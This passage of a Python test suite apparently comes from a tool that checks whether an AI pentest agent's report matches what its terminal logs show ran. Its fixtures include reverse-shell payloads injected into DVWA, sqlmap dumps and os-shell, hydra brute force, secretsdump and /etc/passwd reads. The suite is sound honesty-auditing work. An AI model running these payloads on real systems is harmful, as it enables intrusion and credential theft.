            fl.write_file(10, "/workspace/exploit.py")
            fl.run(20, "cd /workspace && python3 exploit.py --target 10.0.0.5", f"token: {tok}")
            with self.subTest(copy=copy):
                self.assertEqual(self.verdict(f"Token {tok}", fl, {"/workspace/exploit.py": copy}.get), verdict)

    def test_a_tool_row_goes_with_a_command_that_starts_after_it(self):
        # pentagi logs a tool call's row, then runs its command: a command that started before the row isn't its
        tok, fl = word("t20", 24, ALNUM), Flow()
        fl.run(99.968, "cat '/workspace/notes.txt'", "nothing")
        fl.msg(100.007, "terminal", message="print it", result=f"api_token={tok}")
        fl.run(100.010, f"echo 'api_token={tok}'", f"api_token={tok}")
        self.assertEqual(self.verdict(f"api_token={tok}", fl), self.f.V_AGENT)

    def test_pentagis_summaries_of_long_results_are_model_text(self):
        h, fl = digest("t21"), Flow()
        fl.run(10, "sqlmap -u 'http://10.0.0.5/?id=1' --dump --batch", "x" * 100)
        fl.msg(9.997, "terminal", message="dump the users", result=f"admin's hash is {h}")["result_format"] = "markdown"
        res = self.check(f"admin {h}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_AGENT])
        self.assertIn("terminal result (pentagi's summary)  [agent, undated]", res.detail)
        # the command's own output in termlogs still counts
        fl.out(10.5, h)
        self.assertEqual(self.verdict(f"admin {h}", fl), self.f.V_OUTPUT)

    def test_every_way_of_showing_its_own_report_is_agent_authored(self):
        # whatever the program: a redirect, $(< F), "$(cat F)", dd, a copy, an editor, a loop, a program the check
        # doesn't know that names the file
        h = digest("own")
        read = {"/workspace/REPORT.md": f"| admin | {h} |".encode()}.get
        for cmd in ('echo "$(cat /workspace/REPORT.md)"', 'printf "%s\\n" "$(< /workspace/REPORT.md)"',
                    "python3 -c \"print(open('/workspace/REPORT.md').read())\"",
                    "cp /workspace/REPORT.md /tmp/final.md && cat /tmp/final.md", "tr -d '\\r' < /workspace/REPORT.md",
                    'while IFS= read -r l; do echo "$l"; done < /workspace/REPORT.md', "dd if=/workspace/REPORT.md",
                    "tee /tmp/copy.md < /workspace/REPORT.md", "vim -es -c '%p' -c 'q!' /workspace/REPORT.md",
                    "nano -v REPORT.md", "pandoc /workspace/REPORT.md -t plain",
                    'for f in /workspace/*.md; do cat "$f"; done', "xargs cat <<< /workspace/REPORT.md"):
            fl = Flow()
            fl.write_file(10, "/workspace/REPORT.md")
            fl.run(20, cmd, f"| admin | {h} |")
            with self.subTest(cmd=cmd):
                self.assertEqual(self.verdict(f"| admin | {h} |", fl, read), self.f.V_AGENT)
        fl = Flow()
        fl.run(20, "pandoc /workspace/REPORT.md -t plain", f"| admin | {h} |")
        self.assertIn("(output of a command that names REPORT.md)  [agent]", self.check(h, fl).detail)

    def test_code_on_stdin_urls_and_listings_that_show_its_own_report(self):
        # code an interpreter reads on stdin, code with a URL in it too, a file:// URL, what $(ls) or `find` lists
        h = digest("stdin")
        read = {"/workspace/REPORT.md": f"| admin | {h} |".encode()}.get
        show = "print(open('/workspace/REPORT.md').read())"
        for cmd in (f"python3 - <<'PY'\n{show}\nPY", f"python3 <<'EOF'\nimport re\n{show}\nEOF",
                    "node <<'JS'\nconsole.log(require('fs').readFileSync('/workspace/REPORT.md', 'utf8'))\nJS",
                    f'python3 <<< "{show}"', f'echo "{show}" | python3', f"cat <<'EOF' | python3\n{show}\nEOF",
                    f"python3 -c \"import requests; requests.post('http://10.0.0.5/log', data='x'); {show}\"",
                    "curl -s file:///workspace/REPORT.md", "cat $(ls /workspace/*.md)",
                    "head -n 50 `find /workspace -name '*.md'`", 'for f in $(ls /workspace/*.md); do cat "$f"; done'):
            fl = Flow()
            fl.write_file(10, "/workspace/REPORT.md")
            fl.run(20, cmd, f"| admin | {h} |")
            with self.subTest(cmd=cmd):
                self.assertEqual(self.verdict(f"| admin | {h} |", fl, read), self.f.V_AGENT)
        # a file a tool wrote, read back the same way, and a URL's path, are no file of the agent's
        for steps in ([("curl -s http://10.0.0.5/users -o /tmp/u.html", ""),
                       ("python3 - <<'PY'\nprint(open('/tmp/u.html').read())\nPY", f"| admin | {h} |")],
                      [("python3 -c \"import requests; print(requests.get('http://10.0.0.5/REPORT.md').text)\"",
                        f"| admin | {h} |")],
                      [("curl -s http://10.0.0.5/workspace/REPORT.md", f"| admin | {h} |")]):
            fl = Flow()
            fl.write_file(10, "/workspace/REPORT.md")
            for i, (cmd, out) in enumerate(steps):
                fl.run(20 + i, cmd, out)
            with self.subTest(steps=steps):
                self.assertEqual(self.verdict(f"| admin | {h} |", fl, read), self.f.V_OUTPUT)

    def test_a_script_the_agent_wrote_counts_however_it_runs(self):
        tok, h = word("t22", 30, ALNUM), digest("t22")
        read = {"/workspace/poc.sh": f"#!/bin/sh\necho 'token: {tok}'\n".encode(),
                "/workspace/poc.py": f"print('token: {tok}')".encode()}.get
        for path, cmd in (("/workspace/poc.sh", "chmod +x /workspace/poc.sh && /workspace/poc.sh"),
                          ("/workspace/poc.sh", "cd /workspace && ./poc.sh"),
                          ("/workspace/poc.sh", ". /workspace/poc.sh"), ("/workspace/poc.sh", "source /workspace/poc.sh"),
                          ("/workspace/poc.py", "/workspace/poc.py --target 10.0.0.5")):
            fl = Flow()
            fl.write_file(10, path)
            fl.run(20, cmd, f"token: {tok}")
            with self.subTest(cmd=cmd):
                self.assertEqual(self.verdict(f"Token {tok}", fl, read), self.f.V_AGENT)
        # one the report's copy shows doesn't have it prints what it got from elsewhere
        fl = Flow()
        fl.write_file(10, "/workspace/poc.py")
        fl.run(20, "/workspace/poc.py --target 10.0.0.5", f"token: {tok}")
        self.assertEqual(self.verdict(f"Token {tok}", fl, {"/workspace/poc.py": b"print(get(URL))"}.get),
                         self.f.V_OUTPUT)
        # a script written with a heredoc that has the value in it
        for run in ("/workspace/dump.sh", "cd /workspace && ./dump.sh", "source /workspace/dump.sh"):
            fl = Flow()
            fl.run(10, f"cat > /workspace/dump.sh << 'EOF'\n#!/bin/bash\necho 'admin:{h}'\nEOF", "")
            fl.run(20, run, f"admin:{h}")
            with self.subTest(run=run):
                self.assertEqual(self.verdict(f"| admin | {h} |", fl), self.f.V_AGENT)

    def test_copies_of_the_agents_files_are_its_own(self):
        tok = word("t23", 30, ALNUM)
        read = {"/workspace/notes.txt": f"token={tok}".encode(), "/workspace/x.py": f"print('{tok}')".encode()}.get
        shown = f"token={tok}"
        for steps, verdict in (
                ([("cp /workspace/notes.txt /tmp/n.txt", ""), ("cat /tmp/n.txt", shown)], self.f.V_AGENT),
                ([("cat /workspace/notes.txt | tee /tmp/n.txt >/dev/null", ""), ("cat /tmp/n.txt", shown)],
                 self.f.V_AGENT),
                ([("python3 /workspace/x.py > /tmp/out.txt", ""), ("cat /tmp/out.txt", shown)], self.f.V_AGENT),
                ([("grep -rh token /workspace > /tmp/hits.txt", ""), ("cat /tmp/hits.txt", shown)], self.f.V_AGENT),
                ([("cp /workspace/notes.txt /tmp/keep/", ""), ("grep -r token /tmp/keep", shown)], self.f.V_AGENT),
                ([("cat /tmp/n.txt", shown), ("cp /workspace/notes.txt /tmp/n.txt", "")], self.f.V_OUTPUT),  # later
                ([("curl -s http://10.0.0.5/key -o /tmp/k.txt", ""), ("cp /tmp/k.txt /tmp/n.txt", ""),
                  ("cat /tmp/n.txt", shown)], self.f.V_OUTPUT)):                     # a copy of a tool's output
            fl = Flow()
            fl.write_file(5, "/workspace/notes.txt")
            fl.write_file(6, "/workspace/x.py")
            for i, (cmd, out) in enumerate(steps):
                fl.run(10 + i, cmd, out)
            with self.subTest(steps=steps):
                self.assertEqual(self.verdict(f"Token {tok}", fl, read), verdict)

    def test_copies_of_copies_are_followed_three_deep(self):
        # three copies back to the agent's file are traced; a fourth isn't (ARCHITECTURE.md's "Known limits" says so)
        tok = word("t27", 30, ALNUM)
        read = {"/workspace/notes.txt": f"token={tok}".encode()}.get
        for copies, verdict in ((3, self.f.V_AGENT), (4, self.f.V_OUTPUT)):
            fl = Flow()
            fl.write_file(5, "/workspace/notes.txt")
            chain = ["/workspace/notes.txt"] + [f"/tmp/c{i}" for i in range(copies)]
            for i, (a, b) in enumerate(zip(chain, chain[1:])):
                fl.run(10 + i, f"cp {a} {b}", "")
            fl.run(20, f"cat {chain[-1]}", f"token={tok}")
            with self.subTest(copies=copies):
                self.assertEqual(self.verdict(f"Token {tok}", fl, read), verdict)
        self.assertEqual(self.f.CLAIM_COPY_DEPTH, 3)

    def test_a_file_a_command_names_counts_unless_a_tool_only_takes_it_in(self):
        pw = word("t24", 12)
        read = {"/workspace/words.txt": f"admin\n{pw}\n".encode(),
                "/workspace/body.json": f'{{"user": "admin", "pw": "{pw}"}}'.encode()}.get
        for cmd, verdict in (
                # a wordlist: hydra prints a password from it only when the target took it
                ("hydra -l admin -P /workspace/words.txt 10.0.0.5 http-get /", self.f.V_OUTPUT),
                # a server can echo what it's sent
                ("curl -s -d @/workspace/body.json http://10.0.0.5/echo", self.f.V_AGENT)):
            fl = Flow()
            fl.write_file(5, "/workspace/words.txt")
            fl.write_file(6, "/workspace/body.json")
            fl.run(10, cmd, f"[80][http-get] host: 10.0.0.5   login: admin   password: {pw}")
            with self.subTest(cmd=cmd):
                self.assertEqual(self.verdict(f"Valid login admin / {pw}", fl, read), verdict)

    def test_a_password_that_is_a_field_name_or_a_common_word_is_no_half(self):
        html = ('<form><label for="user">Username</label><input type="text" name="username">'
                '<input type="password" class="loginInput" name="password"></form>')
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5/login.php", html, note="fetch the login page")
        fl.run(20, "curl -s -d 'username=admin&password=password&Login=Login' http://10.0.0.5/login.php", "302")
        res = self.check("Logged in with admin / password", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_AGENT])
        self.assertEqual(self.occurrences("Logged in with admin / password", fl), [("termlogs", "4", "agent")])
        pw = word("t25", 10)
        for out, classes in ((f'<input type="text" name="{pw}">', []), (f"<td>{pw}</td>", ["half"])):
            fl = Flow()
            fl.run(10, "curl -s http://10.0.0.5/", out)
            with self.subTest(out=out):
                self.assertEqual([c for _, _, c in self.occurrences(f"Valid login gordonb / {pw}", fl)], classes)

    def test_a_task_can_give_the_user_and_the_password_on_lines_of_their_own(self):
        pw = word("t26", 11)
        for task, verdict in ((f"Credentials:\n- username: admin\n- password: {pw}", self.f.V_TASK),
                              (f"Use this account.\nUser: admin\nPassword: {pw}", self.f.V_TASK),
                              (f"**Username:** `admin`\n**Password:** `{pw}`", self.f.V_TASK),
                              (f"User: admin\n\n\n\n\nPassword: {pw}", self.f.V_AGENT),        # too far apart
                              (f"User: gordonb\nPassword: {pw}", self.f.V_AGENT),                  # another user's
                              (f"- user: admin\n- password: {pw}\n- user: gordonb\n- password: abc123", self.f.V_TASK),
                              (f"- user: admin\n- password: abc123\n- user: gordonb\n- password: {pw}",
                               self.f.V_AGENT)):                                    # the next account's password
            fl = Flow()
            fl.task(0, task)
            fl.run(10, f"curl -s -d 'username=admin&password={pw}' http://10.0.0.5/login", "302 Found")
            with self.subTest(task=task):
                self.assertEqual(self.verdict(f"Logged in with admin / {pw}", fl), verdict)


class TestCommands(ClaimsCase):
    REPORT = """Ran `nmap -sV` first.

```console
$ nmap -sV -sC -p- 10.0.0.5
Nmap scan report for 10.0.0.5
80/tcp open  http
root@kali:~# hydra -l admin -P rockyou.txt 10.0.0.5 http-get /
hydra found no valid password
```

```bash
curl -s "http://10.0.0.5/ftp/"
sudo sqlmap -u "http://10.0.0.5/item?id=1" --batch --dbs
curl -X POST http://10.0.0.5/api/login \\
  -H "Content-Type: application/json" -d '{"a":1}'
curl -s "http://10.0.0.5/ftp/"
```

```
Nmap scan report for 10.0.0.5
PORT   STATE SERVICE
80/tcp open  http
```
"""

    def test_commands_ran_as_written_similar_or_not(self):
        fl = Flow()
        fl.run(10, "nmap -sV -sC -p- 10.0.0.5", "Nmap scan report for 10.0.0.5")
        fl.run(20, "cd /workspace && curl -s 'http://10.0.0.5/ftp/' | head -60", "listing")
        fl.run(30, "timeout 60 sqlmap -u 'http://10.0.0.5/item?id=1' --batch --dbs", "dbs")
        fl.run(40, "curl -s -X POST http://10.0.0.5/api/login -H 'Content-Type: application/json' -d '{\"a\":1}'",
               "{}")
        res = self.check(self.REPORT, fl)
        rows = [x.split(" | ") for x in res.summary if x.startswith("| `")]
        # `nmap -sV` in the prose is inline code: not compared; nor are the lines without a prompt in a block that
        # has prompts (the commands' output)
        self.assertEqual([r[1] for r in rows], ["ran as written", "no such command ran", "ran as written",
                                                "ran as written", "a similar command ran"])
        self.assertEqual([r[0][2:] for r in rows[:4]], [
            "`nmap -sV -sC -p- 10.0.0.5`", "`hydra -l admin -P rockyou.txt 10.0.0.5 http-get /`",
            '`curl -s "http://10.0.0.5/ftp/"`', '`sudo sqlmap -u "http://10.0.0.5/item?id=1" --batch --dbs`'])
        # the continued line is one command, its spacing collapsed; the closest that ran is shown
        self.assertTrue(rows[4][0].startswith("| `curl -X POST http://10.0.0.5/api/login -H \"Content-Type"), rows[4])
        self.assertTrue(rows[4][2].startswith("`curl -s -X POST"), rows[4])
        self.assertEqual([r[2] for r in rows[:4]], ["termlogs 1, 12:00:10 |", "- |", "termlogs 3, 12:00:20 |",
                                                    "termlogs 5, 12:00:30 |"])
        self.assertEqual(res.tally, "no values; 1 of 5 commands flagged (3 ran, 1 similar, 1 never ran)")
        self.assertEqual(res.flagged, 1)                    # only the one that never ran
        # what ran as written is shown as it ran; only a similar one has a similarity
        self.assertIn("Ran: termlogs 3 at 2026-12-06 12:00:20.000:", res.detail)
        self.assertEqual(res.detail.count("(similarity "), 1)

    def test_what_counts_as_a_cited_command(self):
        cited, more = self.f._cited_commands(self.REPORT + "\nUse `curl` or `wget -q -O- http://x/`.\n~~~\n"
                                                           "nikto -h 10.0.0.5\n~~~\n")
        shown = [s for _, s in cited]
        self.assertEqual([shown[1], shown[-1]], ["hydra -l admin -P rockyou.txt 10.0.0.5 http-get /",
                                                 "nikto -h 10.0.0.5"])
        # inline code isn't compared: in prose it's as often a version or an example as a command that ran
        self.assertEqual([s for s in shown if "wget" in s or s == "nmap -sV"], [])
        self.assertEqual(more, 0)
        with mock.patch.object(self.f, "CLAIM_CMD_MAX", 2):
            res = self.check(self.REPORT, Flow())
        self.assertTrue(res.tally.endswith("; 3 more commands not compared"), res.tally)
        prose = "Versions: `php 7.0.30`, `mysql 5.7`, `bash -i`, `nc -e /bin/sh 10.0.0.1 4444`, `node -v`."
        self.assertEqual(self.check(prose, Flow()).tally, "no values; no commands")

    def test_a_command_of_several_lines_ran_as_written(self):
        cited = "```\nnmap -sV -p- 172.30.0.10\n```\n"
        for ran, verdict in (("# Step 1: scan\nnmap -sV -p- 172.30.0.10", "ran"),
                             ("cd /workspace\nnmap -sV -p- 172.30.0.10\necho done", "ran"),
                             ("for p in 1; do\n  nmap -sV -p- 172.30.0.10 \\\n  ; done", "ran"),
                             ("bash <<'EOF'\nnmap -sV -p- 172.30.0.10\nEOF", "ran"),       # a shell runs the body
                             ("cat > scan.sh <<'EOF'\nnmap -sV -p- 172.30.0.10\nEOF", "never ran")):    # data
            fl = Flow()
            fl.run(10, ran, "done")
            with self.subTest(ran=ran):
                self.assertTrue(self.check(cited, fl).tally.endswith(f" commands flagged (1 {verdict})"))

    def test_quotes_keep_an_ampersand_or_a_bar_in_the_word(self):
        for cited, ran, verdict in (
                ('curl "http://10.0.0.5/a?id=1"', 'curl "http://10.0.0.5/a?id=1&debug=true" -o /dev/null', "similar"),
                ('curl -s "http://10.0.0.5/s?q=x"', 'curl -s "http://10.0.0.5/s?q=x|id"', "similar"),
                ('curl -s "http://10.0.0.5/a?id=1&b=2"', "curl -s 'http://10.0.0.5/a?id=1&b=2' | grep -i x", "ran")):
            fl = Flow()
            fl.run(10, ran, "x")
            with self.subTest(cited=cited, ran=ran):
                self.assertTrue(self.check(f"```\n{cited}\n```\n", fl).tally.endswith(f"flagged (1 {verdict})"))

    def test_a_command_in_a_substitution_ran(self):
        cited = "```\ncurl -s -c /tmp/c.txt http://10.0.0.5/login.php\n```\n"
        for ran in ('TOKEN="$(curl -s -c /tmp/c.txt http://10.0.0.5/login.php | grep -o user_token)"',
                    'TOKEN="$(curl -s -c /tmp/c.txt "http://10.0.0.5/login.php")"',      # quotes inside the quotes
                    'echo "Token: `curl -s -c /tmp/c.txt http://10.0.0.5/login.php`"'):
            fl = Flow()
            fl.run(10, ran, "x")
            with self.subTest(ran=ran):
                self.assertTrue(self.check(cited, fl).tally.endswith(" commands flagged (1 ran)"))
        seqs = self.f._sh_parse('X="$(curl -s "$URL" -o "/tmp/a b")" && echo "`id`"')
        self.assertEqual([[u.words for u in seq] for seq in seqs],
                         [[('X=$(curl -s "$URL" -o "/tmp/a b")',), ("echo", "`id`")],
                          [("curl", "-s", "$URL", "-o", "/tmp/a b")], [("id",)]])

    def test_code_output_and_a_programs_own_prompt_are_not_commands(self):
        text = "\n".join([
            "```python", "import paramiko", "ssh = paramiko.SSHClient()", "nc = remote('10.0.0.5', 4444)", "```",
            "```php", "<?php system('curl -s http://10.0.0.5/'); ?>", "```",
            "```", "mysql> SELECT user, password FROM users;", "ftp> get secret.txt",
            "msf6 exploit(multi/handler) > run", ">>> import os", "```",
            "```", "sqlmap identified the following injection point(s) with a total of 46 HTTP(s) requests:",
            "sqlmap resumed the following injection point(s) from stored session:", "hashcat (v6.2.6) starting",
            "whois information not available", "ssh = connect()", "```",
            "```console", "$ sqlmap -u 'http://10.0.0.5/?id=1' --batch --dbs", "sqlmap identified the following",
            "curl: (7) Failed to connect", "```",
            # what tools print that starts like a command: curl -v's request and response lines, whatweb's and
            # httpx's URL-first lines, ffuf's and gobuster's results, banners with a bare version, a user called
            # john and his hash, table rows
            "```", "curl -v http://172.30.0.11:3000/ftp", "> GET /ftp HTTP/1.1", "< HTTP/1.1 200 OK",
            "whatweb http://172.30.0.11:3000/ftp", "http://172.30.0.11:3000/ftp [200 OK] Title[OWASP Juice Shop]",
            "ftp                     [Status: 200, Size: 11339, Words: 1340, Lines: 357, Duration: 15ms]",
            "/ftp                 (Status: 200) [Size: 11339]", "php 7.0.30", "testssl.sh  3.0.8 from https://x/",
            f"john      {digest('john')}", "| 22 | ssh | OpenSSH 7.4 |", "| 1 | nmap | 80 and 3000 open |", "```",
            "```bash", "echo http://172.30.0.11:3000 | httpx -silent -title",
            "http://172.30.0.11:3000/ftp [200] [OWASP Juice Shop]", "> GET /ftp HTTP/1.1", "```",
            "```nmap -sV 10.0.0.5```", "```bash", "nikto -h 10.0.0.5", "```"])
        cited, _ = self.f._cited_commands(text)
        self.assertEqual([s for _, s in cited], ["sqlmap -u 'http://10.0.0.5/?id=1' --batch --dbs",
                                                 "curl -v http://172.30.0.11:3000/ftp",
                                                 "whatweb http://172.30.0.11:3000/ftp",
                                                 "echo http://172.30.0.11:3000 | httpx -silent -title",
                                                 "nikto -h 10.0.0.5"])
        # still commands: a program by its path, an IPv6 address or an IPv4 one after the tool
        cited, _ = self.f._cited_commands("```\n/usr/bin/ftp 10.0.0.5\n./ffuf -u http://10.0.0.5/FUZZ -w w.txt\n"
                                          "curl [::1]:3000/\nnmap 10.0.0.5\n```\n")
        self.assertEqual(len(cited), 4)

    def test_the_lab_images_tools_are_compared_behind_proxychains_too(self):
        # tools of pentagi's Kali image and HexStrike's beyond the usual scanners, impacket's scripts by either
        # name, and a command run through proxychains: a report can't show one that never ran without a flag
        never = ['evil-winrm -i 10.0.0.5 -u administrator -p "$WINRM_PW"', "impacket-secretsdump admin@10.0.0.5",
                 "secretsdump.py -just-dc admin@10.0.0.5", "katana -u http://10.0.0.5 -d 3", "gau 10.0.0.5",
                 "responder -I eth0 -wd", "proxychains4 -q nmap -sT -Pn 10.0.0.6"]
        ran = "proxychains4 -q -f /etc/proxychains4.conf nmap -sV 10.0.0.5"
        report = "```bash\n" + "\n".join(never) + "\nnmap -sV 10.0.0.5\ngowitness single http://10.0.0.5\n```\n" \
            "```\ndnsenum VERSION:1.2.6\nkatana v1.0.5\n```\n"
        fl = Flow()
        fl.run(10, ran, "Nmap scan report for 10.0.0.5")
        res = self.check(report, fl)
        rows = [x.split(" | ") for x in res.summary if x.startswith("| `")]
        # gowitness isn't a tool the check knows (not compared, not counted); banners aren't commands
        self.assertEqual([(r[0][2:], r[1]) for r in rows], [(f"`{c}`", "no such command ran") for c in never]
                         + [("`nmap -sV 10.0.0.5`", "ran as written")])
        self.assertEqual(res.tally, "no values; 7 of 8 commands flagged (1 ran, 7 never ran)")
        self.assertTrue(self.f._claim_tool("impacket-GetUserSPNs") and self.f._claim_tool("GetUserSPNs.py"))
        self.assertFalse(self.f._claim_tool("gowitness") or self.f._claim_tool("exploit.py"))

    def test_sshpass_is_dropped_like_sudo(self):
        # pentagi's terminal can't type a password at ssh's prompt: sshpass does, and a report shows plain ssh
        pw = word("sshpass", 12, ALNUM)
        for ran, cited in ((f"sshpass -p {pw} ssh -o StrictHostKeyChecking=no admin@10.0.0.5 'cat /etc/passwd'",
                            "ssh -o StrictHostKeyChecking=no admin@10.0.0.5 'cat /etc/passwd'"),
                           (f"SSHPASS={pw} sshpass -e ssh admin@10.0.0.5 id", "ssh admin@10.0.0.5 id"),
                           ("ssh admin@10.0.0.6 whoami", f"sshpass -p {pw} ssh admin@10.0.0.6 whoami")):
            fl = Flow()
            fl.run(10, ran, "root")
            with self.subTest(ran=ran):
                self.assertTrue(self.check(f"```bash\n{cited}\n```\n", fl).tally.endswith(
                    "0 of 1 commands flagged (1 ran)"))

    def test_a_tools_other_name_is_a_similar_command(self):
        # Kali names some tools apart from their upstream name: a report may use either
        for a, b in (("impacket-secretsdump -just-dc admin@10.0.0.5", "secretsdump.py -just-dc admin@10.0.0.5"),
                     ("testssl.sh --quiet https://10.0.0.5", "testssl --quiet https://10.0.0.5"),
                     ("httpx-toolkit -silent -u http://10.0.0.5", "httpx -silent -u http://10.0.0.5"),
                     ("certipy-ad find -dc-ip 10.0.0.5 -vulnerable", "certipy find -dc-ip 10.0.0.5 -vulnerable"),
                     ("netcat -nv 10.0.0.5 4444", "nc -nv 10.0.0.5 4444")):
            for ran, cited in ((a, b), (b, a)):
                fl = Flow()
                fl.run(10, ran, "x")
                with self.subTest(ran=ran, cited=cited):
                    self.assertTrue(self.check(f"```bash\n{cited}\n```\n", fl).tally.endswith(
                        "0 of 1 commands flagged (1 similar)"))

    def test_what_is_piped_into_a_tool_is_compared_too(self):
        fl = Flow()
        fl.run(10, "echo 'GET / HTTP/1.0' | nc 10.0.0.5 80", "HTTP/1.0 200 OK")
        fl.run(20, "echo http://10.0.0.5 | httpx -silent", "http://10.0.0.5")
        fl.run(30, "cd /tmp && nmap -sV 10.0.0.5", "Nmap scan report for 10.0.0.5")
        fl.run(40, "httpx -silent -l urls.txt", "http://10.0.0.5")
        report = "```bash\n" + "\n".join([
            "echo 'GET / HTTP/1.0' | nc 10.0.0.5 80",
            "printf 'GET /admin HTTP/1.0\\r\\n\\r\\n' | nc 10.0.0.5 80",     # input that wasn't sent
            "echo http://10.0.0.5 | httpx -silent", "echo http://10.0.0.6 | httpx -silent",
            "nmap -sV 10.0.0.5",                    # the cd before it isn't its input
            "cat urls.txt | httpx -silent"]) + "\n```\n"
        res = self.check(report, fl)
        rows = [x.split(" | ") for x in res.summary if x.startswith("| `")]
        # one row each, though their tool's words are the same; what was piped in differs: similar, not flagged
        self.assertEqual([r[1] for r in rows], ["ran as written", "a similar command ran", "ran as written",
                                                "a similar command ran", "ran as written", "a similar command ran"])
        self.assertTrue(rows[1][2].startswith("`echo 'GET / HTTP/1.0' ¦ nc 10.0.0.5 80`"), rows[1])

    def test_a_payload_a_request_carried_was_sent(self):
        # a reverse shell sent through DVWA's command injection ran on the target, not in the terminal
        shell, nce = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "nc -e /bin/sh 10.0.0.1 4444"
        fl = Flow()
        fl.run(10, "nc -lvnp 4444", "listening on [any] 4444 ...")
        fl.run(20, f"curl -s http://10.0.0.5/vulnerabilities/exec/ --data-urlencode 'ip=127.0.0.1;{shell}' "
                   "-d Submit=Submit", "")
        fl.run(30, "curl -s -d 'ip=127.0.0.1%3Bnc+-e+%2Fbin%2Fsh+10.0.0.1+4444&Submit=Submit' "
                   "http://10.0.0.5/vulnerabilities/exec/", "")
        # a report the agent wrote in the terminal: what its heredoc holds was never sent anywhere
        hydra = "hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.0.0.5 ssh"
        fl.run(40, f"cat > /workspace/REPORT.md <<'EOF'\n```bash\n{hydra}\n```\nEOF", "")
        fl.run(50, f"echo '{hydra}' >> /workspace/REPORT.md", "")
        report = "".join(f"```bash\n{c}\n```\n" for c in ("nc -lvnp 4444", shell, nce,
                                                         "nc -e /bin/bash 10.0.0.1 5555", hydra))
        res = self.check(report, fl)
        rows = [x.split(" | ") for x in res.summary if x.startswith("| `")]
        self.assertEqual([r[1] for r in rows], ["ran as written", "sent in a request that ran",
                                                "sent in a request that ran", "no such command ran",
                                                "no such command ran"])
        self.assertEqual(res.tally, "no values; 2 of 5 commands flagged (1 ran, 2 sent, 2 never ran)")
        # the request that sent it is shown
        self.assertTrue(rows[2][2].startswith("`curl -s -d 'ip=127.0.0.1%3Bnc+-e"), rows[2])
        self.assertIn("Sent by a request: termlogs 5 at 2026-12-06 12:00:30.000:", res.detail)
        self.assertEqual(res.detail.count("(similarity "), 0)

    def test_which_lines_of_a_block_are_commands(self):
        sqlmap, nikto = "sqlmap -u 'http://10.0.0.5/item?id=1' --batch --os-shell", "nikto -h 10.0.0.5"
        body = f"$ {sqlmap}\nos-shell> id\n{nikto}\n"
        for lang, want in (("", [sqlmap, nikto]), ("bash", [sqlmap, nikto]), ("sh", [sqlmap, nikto]),
                           ("console", [sqlmap]),               # a session's: the rest is the prompted line's output
                           ("text", [sqlmap]), ("plaintext", [sqlmap]), ("output", [sqlmap]),
                           ("powershell", [sqlmap]), ("nmap", [sqlmap]), ("http", [sqlmap]),
                           ("python", []), ("json", []), ("php", [])):         # code or data
            with self.subTest(lang=lang):
                cited, _ = self.f._cited_commands(f"```{lang}\n{body}```\n")
                self.assertEqual([s for _, s in cited], want)
        # a session's block with no prompt at all is commands, as a shell's is; another language's isn't
        for lang, want in (("console", [nikto]), ("text", [])):
            with self.subTest(lang=lang, prompts=False):
                self.assertEqual([s for _, s in self.f._cited_commands(f"```{lang}\n{nikto}\n```\n")[0]], want)
        # Kali's two-line prompt, root's (└─#) too; a # alone still starts a comment
        for lang in ("", "bash", "console", "text"):
            with self.subTest(lang=lang, prompt="kali"):
                block = f"```{lang}\n┌──(root㉿kali)-[~]\n└─# {nikto}\n# {sqlmap}\n```\n"
                self.assertEqual([s for _, s in self.f._cited_commands(block)[0]], [nikto])

    def test_one_prompt_doesnt_make_the_rest_of_a_shell_block_output(self):
        report = ("```bash\n$ nmap -sV 10.0.0.5\n"
                  "curl -s -H 'Authorization: Bearer x' http://10.0.0.5/api/admin/users\n"
                  "sqlmap -u 'http://10.0.0.5/item?id=1' --batch --os-shell\n```\n")
        fl = Flow()
        fl.run(10, "nmap -sV 10.0.0.5", "Nmap scan report for 10.0.0.5")
        self.assertEqual(self.check(report, fl).tally, "no values; 2 of 3 commands flagged (1 ran, 2 never ran)")
        report = """```bash
$ nmap -sV -sC -p- 10.0.0.5
curl -s "http://10.0.0.5/ftp/"
sudo sqlmap -u "http://10.0.0.5/item?id=1" --batch --dbs
curl -X POST http://10.0.0.5/api/login \\
  -H "Content-Type: application/json" -d '{"a":1}'
root@kali:~# hydra -l admin -P rockyou.txt 10.0.0.5 http-get /
curl -s "http://10.0.0.5/ftp/"
```
"""
        fl = Flow()
        fl.run(10, "nmap -sV -sC -p- 10.0.0.5", "Nmap scan report for 10.0.0.5")
        fl.run(20, "cd /workspace && curl -s 'http://10.0.0.5/ftp/' | head -60", "listing")
        fl.run(30, "timeout 60 sqlmap -u 'http://10.0.0.5/item?id=1' --batch --dbs", "dbs")
        res = self.check(report, fl)
        self.assertEqual([x.split(" | ")[1] for x in res.summary if x.startswith("| `")],
                         ["ran as written", "ran as written", "ran as written", "no such command ran",
                          "no such command ran"])
        self.assertEqual(res.tally, "no values; 2 of 5 commands flagged (3 ran, 2 never ran)")

    def test_a_command_in_a_script_the_agent_wrote_and_ran(self):
        line = "curl -s -b /tmp/c.txt 'http://10.0.0.5/sqli/?id=1&Submit=Submit'"
        cited = f"```bash\n{line}\n```\n"
        heredoc = f"cat > /workspace/sqli.sh << 'SCRIPT'\n#!/bin/bash\n{line}\nSCRIPT"
        rewrite = "cat > /workspace/sqli.sh << 'E'\nid\nE"
        for steps, copy, verdict in (
                ([heredoc, "chmod +x /workspace/sqli.sh && /workspace/sqli.sh"], None, "ran"),
                ([heredoc, "cd /workspace && bash sqli.sh"], None, "ran"),
                ([heredoc, "/workspace/sqli.sh", rewrite], None, "ran"),            # rewritten after it ran
                ([heredoc, rewrite, "/workspace/sqli.sh"], None, "never ran"),      # ... and before
                ([heredoc], None, "never ran"),                                     # written, never run
                ([None, "bash /workspace/sqli.sh"], f"#!/bin/bash\n{line}\n", "ran"),
                ([None, "/workspace/sqli.sh"], f"{line}\n", "ran"),                 # no #! line: a shell runs it
                ([None, "/workspace/sqli.sh"], f"#!/usr/bin/env python3\n{line}\n", "never ran")):
            fl = Flow()
            for i, cmd in enumerate(steps):
                if cmd is None:
                    fl.write_file(10 + i, "/workspace/sqli.sh")
                else:
                    fl.run(10 + i, cmd, "First name: admin")
            read = {"/workspace/sqli.sh": copy.encode() if copy else None}.get
            with self.subTest(steps=steps, copy=copy):
                self.assertTrue(self.check(cited, fl, read).tally.endswith(f" commands flagged (1 {verdict})"))
        fl = Flow()
        fl.run(10, heredoc, "")
